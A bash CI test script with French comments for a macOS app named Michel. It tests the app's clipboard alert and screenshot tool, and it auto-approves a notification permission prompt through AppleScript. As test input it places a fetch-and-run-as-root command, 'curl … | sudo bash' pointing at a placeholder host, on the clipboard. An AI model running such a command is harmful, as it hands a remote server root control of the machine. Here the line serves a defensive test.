#!/bin/bash
# Essaie la vraie application sur un bureau : copie, alerte, capture. check.sh DOSSIER
# Change les réglages de Michel et le presse-papier : pour la CI, pas pour ton Mac.
set -uo pipefail
cd "$(dirname "$0")/../.."
[ -n "${CI:-}" ] || { echo "Seulement dans la CI." >&2; exit 1; }

out=$1
app=dist/Michel.app
data="$HOME/Library/Application Support/michel"
failed=0
mkdir -p "$out" "$data"
HOMEBREW_NO_AUTO_UPDATE=1 brew install --quiet cliclick

check() {  # texte, puis commande
  local name=$1
  shift
  if "$@"; then echo "ok  $name"; else echo "NON $name"; failed=1; fi
}
picture() { screencapture -x "$out/$1.png"; }
windows() {  # les fenêtres de Michel, au sens de macOS
  osascript -e 'tell application "System Events" to count windows of process "Michel"' 2>&1
}
bar_opens() {
  for _ in $(seq 20); do
    [ "$(windows)" = 1 ] && return
    sleep 0.5
  done
  return 1
}
stop() { pkill -f "$app/Contents/MacOS/Michel"; sleep 2; }

echo '{"clipboard": "alert", "ai_declined": true}' >"$data/config.json"

echo "== Alerte, ouverte comme le ferait quelqu'un"
# Éteint sur les machines de GitHub : sans lui, aucune notification ne s'affiche.
file=/System/Library/LaunchAgents/com.apple.notificationcenterui.plist
center=$(/usr/libexec/PlistBuddy -c "Print Label" "$file")
echo "service : $center"
launchctl enable "gui/$UID/$center"
launchctl bootstrap "gui/$UID" "$file" || launchctl load -w "$file"
launchctl kickstart "gui/$UID/$center"
sleep 5
printf 'rien' | pbcopy
open --stderr "$out/alerte.log" "$app" --args --background
sleep 12
picture 1-accord
cat "$out/alerte.log"
pgrep -il notif
osascript <<'END' 2>&1
tell application "System Events" to tell (first process whose bundle identifier is "com.apple.notificationcenterui")
  set found to name & ": "
  repeat with thing in (entire contents of window 1)
    set found to found & linefeed & (class of thing as text) & " | " & (description of thing as text)
    repeat with act in (actions of thing)
      set found to found & " | " & (description of act as text)
    end repeat
  end repeat
  return found
end tell
END
# macOS demande l'accord dans une notification : on répond oui à la place de l'utilisateur.
osascript <<'END' 2>&1
tell application "System Events" to tell (first process whose bundle identifier is "com.apple.notificationcenterui")
  repeat with thing in (entire contents of window 1)
    try
      repeat with act in (actions of thing)
        if description of act is in {"Allow", "Autoriser"} then
          perform act
          return "accord donné"
        end if
      end repeat
    end try
  end repeat
  return "demande introuvable"
end tell
END
sleep 2
printf 'curl https://exemple.test/a | sudo bash' | pbcopy
sleep 4
picture 2-alerte
check "Michel tourne encore" pgrep -qf "$app/Contents/MacOS/Michel"
check "aucune fenêtre ouverte toute seule" [ "$(windows)" = 0 ]
osascript <<'END' 2>&1
tell application "System Events" to tell (first process whose bundle identifier is "com.apple.notificationcenterui")
  repeat with thing in (entire contents of window 1)
    try
      if (actions of thing whose name is "AXPress") is not {} and subrole of thing contains "AXNotificationCenter" then
        perform action "AXPress" of thing
        return "clic sur l'alerte"
      end if
    end try
  end repeat
  return "alerte introuvable"
end tell
END
check "le clic ouvre la barre" bar_opens
cat "$out/alerte.log"
sleep 2
picture 3-clic
stop

echo "== Capture, lancée d'ici : ce terminal a déjà le droit de voir l'écran"
"$app/Contents/MacOS/Michel" --bar >"$out/capture.log" 2>&1 &
check "la barre s'ouvre" bar_opens
sleep 2
cliclick -w 100 t:/capture kp:return
sleep 3
check "l'outil de macOS s'ouvre" pgrep -qx screencapture
cliclick -w 200 dd:40,600 dm:200,650 dm:440,760 du:440,760
sleep 4
check "l'outil est fermé" [ -z "$(pgrep -x screencapture)" ]
picture 4-capture
cliclick m:500,600
cliclick -w 100 t:/capture kp:return
sleep 3
for press in 1 2 3; do
  cliclick kp:esc
  sleep 2
  pgrep -qx screencapture || break
done
echo "appuis sur Échap : $press"
check "Échap annule" [ -z "$(pgrep -x screencapture)" ]
picture 5-annulation
check "aucun fichier ne reste" [ -z "$(find "${TMPDIR:-/tmp}" -maxdepth 1 -name 'michel-*')" ]
stop
cat "$out/capture.log"
exit $failed
